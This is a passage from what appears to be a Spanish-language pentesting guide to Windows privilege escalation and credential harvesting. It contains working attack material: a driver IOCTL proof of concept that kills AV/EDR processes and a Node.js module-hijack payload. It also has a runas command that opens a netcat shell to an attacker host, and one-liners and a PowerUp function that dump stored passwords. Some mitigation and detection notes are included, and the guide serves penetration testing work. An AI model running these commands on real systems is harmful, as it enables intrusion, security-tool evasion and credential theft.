Algunos controladores de terceros firmados crean su objeto de dispositivo con un SDDL sólido mediante IoCreateDeviceSecure, pero olvidan establecer FILE_DEVICE_SECURE_OPEN en DeviceCharacteristics. Sin este indicador, la DACL segura no se aplica cuando se abre el dispositivo mediante una ruta que contiene un componente adicional, lo que permite a cualquier usuario sin privilegios obtener un identificador usando una ruta de espacio de nombres como:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\aalgo
- \\ .\\amsdk\\anyfile (de un caso real)

Cuando un usuario puede abrir el dispositivo, es posible abusar de los IOCTL con privilegios que expone el controlador para elevar privilegios y manipular el sistema. Entre las capacidades observadas en casos reales:
- Devolver identificadores con acceso total a procesos arbitrarios (robo de tokens / shell de SYSTEM mediante DuplicateTokenEx/CreateProcessAsUser).
- Lectura/escritura sin restricciones del disco en bruto (manipulación sin conexión, trucos de persistencia durante el arranque).
- Terminar procesos arbitrarios, incluidos los procesos protegidos y los protegidos ligeros (PP/PPL), lo que permite eliminar AV/EDR desde el espacio de usuario a través del kernel.

Patrón mínimo de PoC (modo de usuario):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Mitigaciones para desarrolladores
- Establece siempre FILE_DEVICE_SECURE_OPEN al crear objetos de dispositivo que deban estar restringidos por una DACL.
- Valida el contexto del llamante para las operaciones con privilegios. Añade comprobaciones de PP/PPL antes de permitir la terminación de procesos o la devolución de identificadores.
- Restringe los IOCTL (máscaras de acceso, METHOD_*, validación de entradas) y considera modelos con intermediario en lugar de privilegios directos del kernel.

Ideas de detección para defensores
- Supervisa las aperturas desde el modo de usuario de nombres de dispositivo sospechosos (p. ej., \\ .\\amsdk*) y las secuencias específicas de IOCTL que indiquen un abuso.
- Aplica la lista de bloqueo de controladores vulnerables de Microsoft (HVCI/WDAC/Smart App Control) y mantén tus propias listas de permitidos y bloqueados.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>Secuestro de DLL mediante PATH

Si tienes **permisos de escritura dentro de una carpeta incluida en PATH** , podrías secuestrar una DLL que carga un proceso y **elevar privilegios**.<sup>[[2]](#references)</sup>

Comprueba los permisos de todas las carpetas incluidas en PATH:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Para obtener más información sobre cómo aprovechar esta comprobación:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Secuestro de resolución de módulos de Node.js / Electron mediante `C:\node_modules`

Esta es una variante de **búsqueda en ruta no controlada de Windows** que afecta a aplicaciones **Node.js** y **Electron** cuando realizan una importación sin ruta, como `require("foo")`, y el módulo esperado está **ausente**.<sup>[[20]](#references)</sup>

Node resuelve los paquetes recorriendo el árbol de directorios hacia arriba y comprobando las carpetas `node_modules` de cada directorio superior. En Windows, ese recorrido puede llegar a la raíz de la unidad, por lo que una aplicación iniciada desde `C:\Users\Administrator\project\app.js` puede acabar buscando en:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Si un **usuario con pocos privilegios** puede crear `C:\node_modules`, puede colocar un archivo malicioso `foo.js` (o una carpeta de paquete) y esperar a que un **proceso de Node/Electron con más privilegios** intente resolver la dependencia que falta. La carga útil se ejecuta en el contexto de seguridad del proceso víctima, por lo que esto se convierte en una **escalada local de privilegios (LPE)** siempre que el objetivo se ejecute como administrador, desde una tarea programada o un contenedor de servicio con privilegios elevados, o desde una aplicación de escritorio privilegiada que se inicie automáticamente.

Esto es especialmente habitual cuando:

- una dependencia está declarada en `optionalDependencies`<sup>[[22]](#references)</sup>
- una biblioteca de terceros envuelve `require("foo")` en un `try/catch` y continúa si se produce un error
- se eliminó un paquete de las compilaciones de producción, se omitió durante el empaquetado o no se pudo instalar
- el `require()` vulnerable está muy adentro del árbol de dependencias, en lugar de estar en el código principal de la aplicación

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Búsqueda de objetivos vulnerables

Usa **Procmon** para confirmar la ruta de resolución:<sup>[[23]](#references)</sup>

- Filtra por `Process Name` = el ejecutable objetivo (`node.exe`, el archivo EXE de la aplicación Electron o el proceso contenedor)
- Filtra por `Path` `contains` `node_modules`
- Presta atención a `NAME NOT FOUND` y a la última apertura correcta en `C:\node_modules`

Patrones útiles para revisar código en archivos `.asar` desempaquetados o en el código fuente de la aplicación:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Explotación

1. Identifica el **nombre del paquete que falta** mediante Procmon o revisando el código fuente.
2. Crea el directorio raíz de búsqueda si aún no existe:

```powershell
mkdir C:\node_modules
```

3. Coloca un módulo con el nombre exacto esperado:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Activa la aplicación víctima. Si intenta ejecutar `require("foo")` y el módulo legítimo no está presente, Node puede cargar `C:\node_modules\foo.js`.

Algunos ejemplos reales de módulos opcionales que faltan y que encajan con este patrón son `bluebird` y `utf-8-validate`, pero la **técnica** es lo reutilizable: encuentra cualquier **importación sin ruta que falte** y que un proceso privilegiado de Node/Electron en Windows vaya a resolver.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Ideas para la detección y el refuerzo de la seguridad

- Genera una alerta cuando un usuario cree `C:\node_modules` o escriba allí nuevos archivos o paquetes `.js`.
- Busca procesos con alta integridad que lean desde `C:\node_modules\*`.
- Incluye todas las dependencias de ejecución en producción y audita el uso de `optionalDependencies`.
- Revisa si el código de terceros contiene patrones silenciosos como `try { require("...") } catch {}`.
- Desactiva las comprobaciones opcionales cuando la biblioteca lo permita (por ejemplo, algunas implementaciones de `ws` pueden evitar la comprobación heredada de `utf-8-validate` con `WS_NO_UTF_8_VALIDATE=1`).

## <span class="translation-source-anchor" id="network"></span>Red

### <span class="translation-source-anchor" id="shares"></span>Recursos compartidos

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>archivo hosts

Busca otros equipos conocidos codificados de forma fija en el archivo hosts

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Interfaces de red y DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Puertos abiertos

Comprueba desde el exterior si hay **servicios restringidos**

```bash
netstat -ano #Opened ports?
```

Para un proceso que escucha localmente, correlaciona su PID con el propietario del proceso, la ruta del ejecutable y cualquier servicio o tarea programada que lo inicie. Un servicio de control remoto solo puede proporcionar acceso como el usuario del escritorio si sus controles de autenticación y comandos lo permiten. Una aplicación TCP personalizada que se ejecuta con una cuenta con más privilegios es un objetivo de revisión independiente: el proceso que escucha y la ruta del binario son indicios pasivos, mientras que una vía autenticada de corrupción de memoria requiere analizar ese binario específico y las entradas a las que puede acceder. Si parece que un puerto expuesto pertenece a un proceso del sistema, compáralo con [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) antes de atribuirlo al servicio de backend; una regla de reenvío por sí sola no demuestra que se pueda acceder al destino ni que sea vulnerable.

### <span class="translation-source-anchor" id="routing-table"></span>Tabla de enrutamiento

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>Tabla ARP

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Reglas del firewall

[**Consulta esta página para ver comandos relacionados con el firewall**](../basic-cmd-for-pentesters.md#firewall) **(enumerar reglas, crear reglas, desactivar, desactivar...)**

Más[ comandos para enumerar la red aquí](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Subsistema de Windows para Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

El binario `bash.exe` también se puede encontrar en `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

Si obtienes acceso como usuario root, puedes escuchar en cualquier puerto (la primera vez que uses `nc.exe` para escuchar en un puerto, aparecerá una ventana gráfica que te preguntará si `nc` debe estar permitido por el firewall).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Para iniciar bash fácilmente como root, puedes probar `--default-user root`

Puedes explorar el sistema de archivos de `WSL` en la carpeta `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\`

Ser `root` en Linux dentro de WSL no otorga por sí mismo derechos de administrador de Windows. Si la identidad actual de Windows puede leer el sistema de archivos de una distribución, revisa los archivos del historial del shell (incluido `/root/.bash_history`) en busca de comandos que puedan haber registrado credenciales; la elevación de privilegios sigue requiriendo una cuenta válida con privilegios superiores y una vía de autenticación permitida. La estructura `LocalState\rootfs` corresponde a instalaciones antiguas de WSL; WSL 2 suele almacenar la distribución en un [disco virtual `ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space), así que primero identifica la distribución y la ruta de almacenamiento reales. Evita imprimir el contenido del historial durante la enumeración automatizada.

## <span class="translation-source-anchor" id="windows-credentials"></span>Credenciales de Windows

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Credenciales de inicio de sesión de Windows

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Considera `DefaultUserName` y `DefaultDomainName` como contexto de la cuenta, no como credenciales. Un valor no vacío de `DefaultPassword` o `AltDefaultPassword` constituye un hallazgo de contraseña en texto sin formato en el registro. Si `AutoAdminLogon=1` pero no se puede leer ninguna contraseña en texto sin formato, eso es solo un indicio: [Sysinternals Autologon puede almacenar la contraseña como un secreto de LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), y las lecturas habituales del registro no permiten determinar si ese secreto existe o si se puede recuperar. Revisa los derechos de acceso y la configuración real de inicio de sesión antes de informar de una exposición de credenciales.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Administrador de credenciales / Almacén de Windows

Desde [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
El Almacén de Windows guarda credenciales de servidores, sitios web y otros programas que **Windows** puede usar para **iniciar sesión automáticamente por los usuarios**. Al principio, podría parecer que los usuarios pueden guardar credenciales de sitios como Facebook, Twitter o Gmail y hacer que los navegadores inicien sesión automáticamente, pero no funciona así.

El Almacén de Windows guarda credenciales que Windows puede usar para iniciar sesión automáticamente por los usuarios, lo que significa que cualquier **aplicación de Windows que necesite credenciales para acceder a un recurso** (un servidor o un sitio web) **puede usar este Administrador de credenciales** y el Almacén de Windows, y utilizar las credenciales proporcionadas en vez de que los usuarios introduzcan el nombre de usuario y la contraseña cada vez.

A menos que las aplicaciones interactúen con el Administrador de credenciales, no creo que puedan usar las credenciales de un recurso determinado. Así que, si tu aplicación quiere utilizar el almacén, debería **comunicarse de algún modo con el Administrador de credenciales y solicitar las credenciales de ese recurso** en el almacén predeterminado.

Usa `cmdkey` para enumerar las credenciales almacenadas en el equipo.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Luego puedes usar `runas` con la opción `/savecred` para utilizar las credenciales guardadas. En el siguiente ejemplo se llama a un binario remoto mediante un recurso compartido SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Uso de `runas` con un conjunto de credenciales proporcionado.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Ten en cuenta que mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), o desde el [módulo de PowerShell de Empire](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>PasswordVault de UWP / Almacén de credenciales

Las aplicaciones UWP modernas de Windows, Microsoft Edge y los servicios modernos del sistema almacenan tokens de autenticación y contraseñas en texto sin cifrar en `PasswordVault` de la Plataforma universal de Windows (UWP) (también expuesto como `Web Credentials` en `vaultcmd`). Este espacio de almacenamiento está aislado por sesión y se puede descifrar de forma nativa sin privilegios administrativos ni derechos de `SeDebugPrivilege`.

Ejecuta este comando de PowerShell dentro de la sesión activa del usuario para volcar y descifrar al instante todos los nombres de usuario y contraseñas almacenados en texto sin cifrar:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

La **API de protección de datos (DPAPI)** proporciona un método para cifrar datos de forma simétrica, utilizado principalmente en el sistema operativo Windows para el cifrado simétrico de claves privadas asimétricas. Este cifrado aprovecha un secreto del usuario o del sistema para contribuir significativamente a la entropía.

**DPAPI permite cifrar claves mediante una clave simétrica derivada de las credenciales de inicio de sesión del usuario**. En los casos de cifrado del sistema, utiliza los secretos de autenticación de dominio del sistema.

Las claves RSA de usuario cifradas mediante DPAPI se almacenan en el directorio `%APPDATA%\Microsoft\Protect\{SID}`, donde `{SID}` representa el [identificador de seguridad](https://en.wikipedia.org/wiki/Security_Identifier) del usuario. **La clave DPAPI, ubicada junto a la clave maestra que protege las claves privadas del usuario en el mismo archivo**, suele constar de 64 bytes de datos aleatorios. (Es importante tener en cuenta que el acceso a este directorio está restringido, lo que impide enumerar su contenido mediante el comando `dir` en CMD, aunque sí se puede enumerar mediante PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Puedes usar el **módulo de mimikatz** `dpapi::masterkey` con los argumentos adecuados (`/pvk` o `/rpc`) para descifrarla.

Los **archivos de credenciales protegidos por la contraseña maestra** suelen encontrarse en:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Puedes usar el **módulo de mimikatz** `dpapi::cred` con el `/masterkey` adecuado para descifrarlo.\
Puedes **extraer muchas** **claves maestras** de **la memoria** con el módulo `sekurlsa::dpapi` (si tienes privilegios de root).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Credenciales de PowerShell

Las **credenciales de PowerShell** se usan a menudo para tareas de **creación de scripts** y automatización como una forma práctica de almacenar credenciales cifradas. Las credenciales se protegen mediante **DPAPI**, lo que normalmente significa que solo puede descifrarlas el mismo usuario en el mismo equipo en que se crearon.

Una credencial exportada puede tener un nombre de archivo arbitrario o una ruta `.xml`. Si un script o un inventario de archivos apunta a uno, resuelve el directorio de perfil real de la cuenta en lugar de dar por hecho que es `C:\Users`: [Windows puede ubicar los perfiles en otro lugar](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Un archivo legible es solo un indicio; [Windows vincula una credencial cifrada al usuario y al equipo que la exportaron mediante `Export-Clixml`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), y cualquier cuenta recuperada debe tener, por separado, permisos válidos en el servicio previsto. Inspecciona primero las rutas y las ACL, sin mostrar valores cifrados ni en texto sin cifrar durante la enumeración rutinaria.

Para **descifrar** credenciales de PowerShell desde el archivo que las contiene, puedes hacer lo siguiente:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### Wi‑Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Conexiones RDP guardadas

Puedes encontrarlas en `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
y en `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Comandos ejecutados recientemente

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Administrador de credenciales de Escritorio remoto**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Usa el módulo `dpapi::rdg` de **Mimikatz** con el `/masterkey` adecuado para **descifrar cualquier archivo .rdg**\
Puedes **extraer muchas claves maestras DPAPI** de la memoria con el módulo `sekurlsa::dpapi` de Mimikatz

**mRemoteNG usa un almacén de conexiones distinto.** Inspecciona el XML legible en `%APPDATA%\mRemoteNG` y en los Documentos del usuario, incluidos los archivos con nombres corrientes como `config.xml`. Identifica el esquema de conexiones y los atributos `Password` cifrados antes de considerar un archivo XML como posible fuente de credenciales. El valor almacenado no es una contraseña de DPAPI/RDCMan; su recuperación depende de la configuración de cifrado del archivo y de si se usó una contraseña maestra personalizada. Evita imprimir valores cifrados durante una enumeración amplia.

Las **exportaciones de perfiles de Remote Desktop Plus** también pueden ser legibles en directorios de usuario o en una carpeta de administración compartida. Una exportación heredada `profiles.xml` contiene entradas `Data/Profile` con elementos `ProfileName`, `Password` y `Secure`. Considera un elemento de contraseña no vacío como una posible fuente de credenciales, sin imprimirlo ni asumir que es texto sin cifrar: [el proveedor señala](https://www.donkz.nl/) que la protección del perfil puede vincularse a la cuenta y al equipo que lo crearon, o configurarse con menos restricciones. Confirma el origen del archivo y las condiciones de recuperación antes de confiar en él.

### <span class="translation-source-anchor" id="sticky-notes"></span>Notas rápidas

La gente suele usar la aplicación Notas rápidas en las estaciones de trabajo Windows para **guardar contraseñas** y otra información, sin darse cuenta de que es un archivo de base de datos. Este archivo se encuentra en `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` y siempre merece la pena buscarlo y examinarlo.

A veces, la gente guarda contraseñas y otra información en aplicaciones de notas adhesivas. La aplicación Notas rápidas empaquetada de Microsoft suele guardar las notas en `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; las aplicaciones antiguas o diferentes pueden usar otros almacenes del perfil de usuario, incluido LevelDB. Identifica la aplicación instalada y el formato de almacenamiento antes de interpretar la ausencia de un archivo SQLite como si no hubiera notas.

Si Notas rápidas usa el registro de escritura anticipada (WAL) de SQLite, una copia de `plum.sqlite` por sí sola puede omitir notas confirmadas recientemente. Conserva el archivo `plum.sqlite-wal` correspondiente junto con una copia coherente de la base de datos e incluye `plum.sqlite-shm` cuando esté disponible; el índice de memoria compartida se puede reconstruir, pero el WAL forma parte del estado persistente de la base de datos. Consulta [la documentación de WAL de SQLite](https://www.sqlite.org/wal.html). Una nota que contiene un nombre de cuenta o una contraseña es solo una pista sobre credenciales: verifica por separado la cuenta, los permisos de acceso y la reutilización de contraseñas. Un registro cifrado del administrador de contraseñas requiere, además, la clave de descifrado real y una interpretación específica de la aplicación antes de poder establecer que permite iniciar sesión con privilegios superiores.

### AppCmd.exe

**Ten en cuenta que, para recuperar contraseñas de AppCmd.exe, debes ser administrador y ejecutarlo con un nivel de integridad alto.**\
**AppCmd.exe** se encuentra en el directorio `%systemroot%\system32\inetsrv\`.\
Si este archivo existe, es posible que se hayan configurado algunas **credenciales** que se puedan **recuperar**.

Este código se extrajo de [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Compruebe si existe `C:\Windows\CCM\SCClient.exe`.\
Los instaladores se **ejecutan con privilegios de SYSTEM**; muchos son vulnerables a **la carga lateral de DLL (información de** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Archivos y Registro (credenciales)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Artefactos de credenciales en el Registro de herramientas de soporte

Algunas instalaciones antiguas de asistencia remota conservan nombres de valores relacionados con contraseñas en claves fijas del Registro de la aplicación. Por ejemplo, según la [explicación del proveedor sobre la clave del Registro](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988), `SecurityPasswordAES` de TeamViewer identificaba una contraseña de sesión estática configurada en las versiones anteriores a la 9. Un marcador en el nombre de un valor es solo una pista para investigar: verifica la versión instalada, si se pueden leer los datos del valor, su formato y el comportamiento de autenticación actual antes de evaluar esas credenciales. Para pasar de una contraseña de asistencia remota a una cuenta de Windows con más privilegios, también es necesario confirmar que la contraseña se reutiliza realmente y que se tiene autorización para esa cuenta. No incluyas texto cifrado ni contraseñas recuperadas en los resultados habituales de enumeración.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Hojas de cálculo compartidas con hojas protegidas

Si se sospecha que un libro compartido legible contiene datos de cuentas, distingue el **cifrado de archivos** de la protección de hojas de cálculo o de las columnas ocultas. [Microsoft indica](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) que la protección de hojas de cálculo controla la edición y no es una función de seguridad; por sí sola, no demuestra que el contenido del libro esté cifrado. Revisa únicamente archivos autorizados y pertinentes, y evita mostrar posibles secretos durante una enumeración amplia. Una ruta `.xlsx` legible, una hoja protegida o una columna oculta no demuestran por sí solas que existan credenciales ni que alguna cuenta tenga privilegios superiores; verifica por separado los datos reales y los permisos actuales de la cuenta.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Cambios retenidos por el servidor de CI

Un servidor de CI puede conservar los cambios de código fuente enviados en su directorio de datos incluso después de que finalice la compilación. [TeamCity documenta](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes` como almacenamiento de cambios de ejecución remota; el directorio de datos se puede configurar y no necesariamente está en `ProgramData`. Un parche legible puede conservar referencias eliminadas o añadidas a un archivo de credenciales, una clave de cifrado o un script que use ambos. Por ejemplo, un flujo de trabajo de PowerShell `ConvertTo-SecureString -Key` necesita tanto la clave AES como la cadena cifrada; [Microsoft documenta](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) que la clave se proporciona por separado. Primero revise solo los nombres de los parches a los que tenga acceso y, luego, inspeccione el contenido pertinente con la autorización correspondiente, sin mostrar secretos en la salida de enumeración rutinaria. Una ruta de parche, un valor cifrado o una referencia a una clave, por sí solos, no demuestran que haya credenciales válidas ni acceso con mayores privilegios. Restrinja las ACL de los directorios de datos y evite incluir secretos en los cambios de compilación.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Rotación personalizada de contraseñas de administrador local

Un rotador de contraseñas creado internamente puede almacenar una contraseña cifrada de administrador local en un servicio local y guardar las credenciales de su almacén de datos en un archivo `.env` legible o junto al binario del actualizador. Revise conjuntamente la tarea programada del actualizador, la cuenta, las ACL de configuración, el proceso de escucha y los permisos del almacén de datos. Un almacén de datos limitado a la interfaz de loopback sigue siendo accesible para un usuario local que tenga credenciales válidas, pero la autenticación por sí sola no demuestra que tenga permiso para leer los registros pertinentes. Si la semilla de cifrado o el material de la clave están accesibles junto al texto cifrado, revise la derivación exacta de la clave antes de confiar en el cifrado. Un esquema que deriva de forma determinista una clave AES a partir de una semilla expuesta mediante [`math/rand`](https://pkg.go.dev/math/rand) de Go no es adecuado para proteger esa contraseña; Go documenta que ese paquete no es apropiado para generar valores aleatorios en contextos sensibles a la seguridad. Confirme que cualquier contraseña recuperada siga vigente y pertenezca a una cuenta del grupo Administradores local antes de considerarla una vía para escalar privilegios. Una tarea programada, una ruta `.env` o un bloque cifrado, por sí solos, no demuestran ninguna de esas condiciones. No incluya contraseñas ni material de claves en la salida de enumeración rutinaria.

Use [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview) para administrar las contraseñas de administrador local. Su almacenamiento en directorio o respaldado por Entra y sus controles de acceso son distintos de los de un almacén de datos local personalizado; los [roles de Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) también determinan si un usuario autenticado del almacén de datos puede leer un índice específico.

